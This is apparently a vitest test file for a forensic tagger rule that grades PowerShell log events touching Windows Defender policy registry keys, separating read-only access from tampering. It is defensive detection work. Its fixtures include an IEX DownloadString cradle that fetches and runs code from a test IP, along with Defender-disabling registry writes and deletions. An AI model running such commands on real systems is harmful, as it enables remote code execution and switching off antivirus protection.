import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { correlateEvents } from "../../src/analysis/correlate.js";
import { parseSiemExport, type SiemEvent } from "../../src/analysis/siemImport.js";
import { applyToForensicEvent, runTagger } from "../../src/analysis/tagger.js";
import { compileText } from "../../src/analysis/taggerStore.js";

// win_defender_registry_tamper matches a Defender registry PATH in the text. PowerShell 4103 logs the
// commands of a pipeline with their arguments, so a script that only read the setting was High.

const RULE = "win_defender_registry_tamper";
const NOTE = "[setting only read:";
const ATP = "HKLM:\\Software\\Policies\\Microsoft\\Windows Advanced Threat Protection\\DeviceTagging";
const AV = "HKLM:\\Software\\Policies\\Microsoft\\Windows Defender";

const run = (name: string): string => `CommandInvocation(${name}): "${name}"`;
const bind = (command: string, name: string, value: string): string =>
  `ParameterBinding(${command}): name="${name}"; value="${value}"`;
const read = (path: string, command = "Get-ItemProperty"): string =>
  [run(command), bind(command, "Path", path)].join("\r\n");

const record = (payload: string, over: Record<string, unknown> = {}) => ({
  TimeCreated: "2026-03-01T08:00:00.000Z",
  "@timestamp": "2026-03-01T08:00:00.000Z",
  Computer: "ws01.example.test",
  Channel: "Microsoft-Windows-PowerShell/Operational",
  EventID: 4103,
  EventData: { ContextInfo: "Severity = Informational", Payload: payload },
  ...over,
});
const RULES = compileText(readFileSync(new URL("../../data/tags.yaml", import.meta.url), "utf8"));
const tag = (event: SiemEvent) => {
  const row = { ...event, relatedFindingIds: [], sourceScreenshots: [] };
  const [match] = runTagger([row], RULES).perEvent;
  return {
    rules: match?.ruleIds ?? [],
    severity: match ? applyToForensicEvent(row, match).severity : row.severity,
    description: event.description,
  };
};
const grade = (payload: string, over?: Record<string, unknown>) => {
  const { events } = parseSiemExport(JSON.stringify([record(payload, over)]));
  expect(events).toHaveLength(1);
  return tag(events[0]);
};

describe("a Defender registry setting that PowerShell only read", () => {
  it.each([
    ["Get-ItemProperty", read(ATP)],
    ["Get-ItemPropertyValue", read(ATP, "Get-ItemPropertyValue")],
    ["Test-Path", read(ATP, "Test-Path")],
    [
      "a printed line",
      [run("Write-Verbose"), bind("Write-Verbose", "Message", `Path ${ATP}\\ exists`)].join("\r\n"),
    ],
    [
      "a read written to a file",
      [read(ATP), run("Out-File"), bind("Out-File", "FilePath", "C:\\Temp\\a.txt")].join("\r\n"),
    ],
    ["a read of a missing key", `${read(ATP)}\r\nNonTerminatingError(Get-ItemProperty): "Cannot find path"`],
  ])("is Info with a note: %s", (_name, payload) => {
    const r = grade(payload);
    expect(r.rules).not.toContain(RULE);
    expect(r.severity).toBe("Info");
    expect(r.description).toContain(NOTE);
  });

  it("puts no note on a read of any other setting", () => {
    expect(grade(read("HKLM:\\Software\\Vendor\\App")).description).not.toContain(NOTE);
  });
});

describe("stays High", () => {
  const set = (command: string, path = ATP): string =>
    [run(command), bind(command, "Path", path), bind(command, "Name", "DisableAntiSpyware")].join("\r\n");

  it.each([
    ["Set-ItemProperty", set("Set-ItemProperty")],
    ["New-ItemProperty", set("New-ItemProperty")],
    ["Remove-Item", set("Remove-Item")],
    ["an alias", set("sp")],
    ["a module-qualified name", set("Microsoft.PowerShell.Management\\Set-ItemProperty")],
    ["reg.exe", [run("reg.exe"), bind("Out-String", "InputObject", ATP + "\\")].join("\r\n")],
    ["Invoke-CimMethod", set("Invoke-CimMethod")],
    ["a script's own function", [run("Write-Log"), bind("Write-Log", "Message", ATP + "\\")].join("\r\n")],
    ["a key object, which can be opened for writing", read(ATP, "Get-Item")],
    ["a script block in the pipeline", `${read(ATP)}\r\n${run("ForEach-Object")}`],
    ["Select-Object, whose computed column can run code", `${read(ATP)}\r\n${run("Select-Object")}`],
    ["Sort-Object, likewise", `${read(ATP)}\r\n${run("Sort-Object")}`],
    ["Format-List, likewise", `${read(ATP)}\r\n${run("Format-List")}`],
    ["New-Object", `${run("New-Object")}\r\n${bind("New-Object", "ArgumentList", ATP + "\\")}`],
    ["a read that feeds a write", `${read(ATP)}\r\n${run("Set-ItemProperty")}`],
    [
      "a write far past the clipped text",
      `${read(ATP)}\r\n${bind("Get-ItemProperty", "Name", "x".repeat(3000))}\r\n${run("Set-ItemProperty")}`,
    ],
    [
      "a payload too long to be sure it is whole",
      `${read(ATP)}\r\n${bind("Get-ItemProperty", "Name", "x".repeat(31000))}`,
    ],
    ["no command at all", bind("Get-ItemProperty", "Path", ATP + "\\")],
    [
      "a command whose name imitates a read",
      `CommandInvocation(Get-ItemProperty)x): "Get-ItemProperty)x"\r\n${bind("a", "Path", ATP + "\\")}`,
    ],
  ])("%s", (_name, payload) => {
    const r = grade(payload);
    expect(r.rules).toContain(RULE);
    expect(r.severity).toBe("High");
    expect(r.description).not.toContain(NOTE);
  });

  it("a read of the exclusion list, which shows where malware is not scanned", () => {
    expect(grade(read(`${AV}\\Exclusions\\Paths`)).rules).toContain(RULE);
  });

  it("a payload that writes the note's own text", () => {
    const forged = `${set("Set-ItemProperty")}\r\n${bind("Set-ItemProperty", "Value", `${NOTE} nothing was changed]`)}`;
    const r = grade(forged.replace(`${ATP}`, `${ATP}`));
    expect(r.rules).toContain(RULE);
    expect(r.description).not.toContain(NOTE);
  });

  it("a script block (4104) that names the path", () => {
    const r = grade("", {
      EventID: 4104,
      EventData: { ScriptBlockText: `Get-ItemProperty '${ATP}\\'` },
    });
    expect(r.rules).toContain(RULE);
  });

  it("the same first 400 characters, once as a read and once as a write, are two rows", () => {
    const long = `${read(ATP)}\r\n${bind("Get-ItemProperty", "Name", "x".repeat(900))}`;
    const { events } = parseSiemExport(
      JSON.stringify([record(long), record(`${long}\r\n${run("Set-ItemProperty")}`)]),
    );
    expect(events.map((e) => tag(e).severity).sort()).toEqual(["High", "Info"]);
  });

  it.each([false, true])(
    "a write merged with a read of the same time and clipped text (reversed: %s)",
    (rev) => {
      const long = `${read(ATP)}\r\n${bind("Get-ItemProperty", "Name", "x".repeat(900))}`;
      const rows = [long, `${long}\r\n${run("Set-ItemProperty")}`].map((payload, i) => {
        const [event] = parseSiemExport(JSON.stringify([record(payload)])).events;
        return { ...event, id: `e${i}`, relatedFindingIds: [], sourceScreenshots: [] };
      });
      const merged = correlateEvents(rev ? [...rows].reverse() : rows);
      expect(merged).toHaveLength(1);
      expect(tag(merged[0]).rules).toContain(RULE);
    },
  );

  it("two copies of one read keep the note", () => {
    const rows = [0, 1].map((i) => {
      const [event] = parseSiemExport(JSON.stringify([record(read(ATP))])).events;
      return { ...event, id: `e${i}`, relatedFindingIds: [], sourceScreenshots: [] };
    });
    const merged = correlateEvents(rows);
    expect(merged).toHaveLength(1);
    expect(tag(merged[0]).rules).not.toContain(RULE);
  });

  it("another finding on a read-only row keeps its grade", () => {
    const payload = `${read(ATP)}\r\n${bind("Get-ItemProperty", "Name", "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')")}`;
    const r = grade(payload);
    expect(r.rules).not.toContain(RULE);
    expect(["Medium", "High"]).toContain(r.severity);
  });
});

// #4252: event 800 of the older log holds the whole source line beside the details.
describe("the same setting in a pipeline record of the older log (event 800)", () => {
  const old = (command: string, details: string, total = 1) =>
    grade("", {
      Channel: "Windows PowerShell",
      EventID: 800,
      EventData: {
        Data: [command, `\tDetailSequence=1\r\n\tDetailTotal=${total}\r\n\r\n\tUserId=CORP\\demo-a`, details],
      },
    });
  const LOOK = `Get-ItemProperty '${ATP}\\'`;

  it.each([
    ["named in the command and the details", LOOK, read(ATP)],
    ["named in the details only", "Get-ItemProperty $p -Name $n", read(ATP)],
    ["named in the command only", LOOK, run("Get-ItemProperty")],
  ])("is Info with a note when it was only read: %s", (_name, command, details) => {
    const r = old(command, details);
    expect(r.rules).not.toContain(RULE);
    expect(r.severity).toBe("Info");
    expect(r.description).toContain(NOTE);
  });

  it.each([
    ["a write", `Set-ItemProperty '${ATP}\\' -Name x -Value 1`, run("Set-ItemProperty")],
    ["a write later in the line", `${LOOK}; reg add '${ATP}\\' /v x /d 1 /f`, read(ATP)],
    ["a removal later in the line", `${LOOK}; reg.exe delete '${ATP}\\' /f`, read(ATP)],
    ["a removal by a cmdlet", `${LOOK}; Remove-ItemProperty '${ATP}\\' -Name x`, read(ATP)],
    ["a command in the details that is not known to read", LOOK, `${read(ATP)}\r\n${run("Write-Log")}`],
    ["no details", LOOK, ""],
    [
      "the exclusion list, in the command",
      `Get-ItemProperty '${AV}\\Exclusions\\Paths'`,
      run("Get-ItemProperty"),
    ],
    ["the exclusion list, in the details", "Get-ItemProperty $p", read(`${AV}\\Exclusions\\Paths`)],
    ["a line too long to be sure it is whole", `${LOOK} ${"x".repeat(31_000)}`, read(ATP)],
  ])("stays High: %s", (_name, command, details) => {
    const r = old(command, details);
    expect(r.rules).toContain(RULE);
    expect(r.severity).toBe("High");
    expect(r.description).not.toContain(NOTE);
  });

  it("stays High when the rest of its details is in another record", () => {
    expect(old(LOOK, read(ATP), 2).rules).toContain(RULE);
  });
});
